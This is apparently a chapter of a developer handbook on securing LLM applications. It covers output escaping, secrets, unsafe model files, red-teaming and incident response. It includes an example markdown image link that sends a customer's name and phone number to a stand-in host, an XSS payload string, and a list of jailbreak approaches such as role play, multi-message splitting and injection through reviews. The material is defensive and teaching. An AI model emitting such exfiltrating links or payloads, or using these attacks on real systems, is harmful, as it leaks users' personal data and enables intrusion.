The most annoying incidents happen not because somebody "deceived the model" but because its answer was used **without a check**, as if a colleague had written it.

## The model's output is somebody else's text

Treat it exactly as you treat a line from a form on the site:

- **HTML.** The answer gets on the page with escaping. Otherwise a review with a script inside will run in the operator's browser.
- **SQL and commands.** Never execute what the model has written directly. A set of ready queries with parameters, a user of the database with the right to read only, an isolated environment.
- **Links and pictures.** This is the least known hole, and we'll look at it more closely.

```python
from html import escape
from urllib.parse import urlsplit

answer = "Your order is on its way! ![status](https://pictures.example.net/p.png?d=Olha+Koval+0671234567)"
address = answer[answer.index("](") + 2:-1]
print("the browser will go to:", urlsplit(address).hostname)
print("and will take with it: ", urlsplit(address).query)
print("escaping:", escape("<img src=x onerror=alert(1)>"))
```

```text
the browser will go to: pictures.example.net
and will take with it:  d=Olha+Koval+0671234567
escaping: &lt;img src=x onerror=alert(1)&gt;
```

The client sees an ordinary answer. But the browser loads the picture **by itself**, and the owner of the site gets everything that the model has been persuaded to put into the address. No click is needed. The protection is a list of permitted sites for pictures and links, both in the code and in the page's settings (*Content Security Policy*).

## Secrets

- Keys only in a secret store, separate for each environment and with the smallest rights.
- Not in a prompt, not in the code, not in a notebook, not in a log. Bots find a key in a public repository within minutes.
- Replacing a key should take minutes, and it should be rehearsed.
- A limit of spending on the provider's side: then even a stolen key won't ruin you.

## Somebody else's models and packages

A file with weights may turn out to be a program: `pickle` executes code when it's opened. Therefore take `safetensors`, load only from sources you trust, pin the version by hash, and treat the switch `trust_remote_code=True` as launching a stranger's program. The same goes for MCP servers, plugins and ready prompts from the internet.

## A red team

A **red team** attacks its own system before others do. You don't need hackers for this: half a day, several colleagues from different departments and a table are enough.

1. **Goals, not phrases**: "get somebody else's address", "get a refund without a reason", "make it say something shameful", "make it spend a lot".
2. For each goal, different ways: directly, by a role play, in parts over several messages, in another language, through a review or a file.
3. **Several attempts each.** The model answers differently each time, and an attack that works once in twenty times works: the attacker has as many attempts as needed.
4. Everything that worked becomes a permanent case in the set.
5. Alongside, check **harmless** questions on dangerous topics: "how do I wash off bleach?" Security that refuses everyone isn't success either.

And remember what zero means. If out of 30 attempts none succeeded, that isn't "0%": the real share may well be up to 10%. The **rule of three** is simple: with no successes in `n` attempts, the upper limit is approximately `3 / n`.

## When it has happened

Write the order of actions down before it's needed:

1. **Stop**: the red button, turning off a tool, replacing a key.
2. **Preserve**: the logs and traces, before they're deleted by the schedule.
3. **Find out the extent**: whose data, for what period.
4. **Report**: to clients and the authorities. The European GDPR gives 72 hours for a report about a leak of personal data, so lawyers are called on the first day.
5. **Close it** and add a case to the set, so that it doesn't happen again.
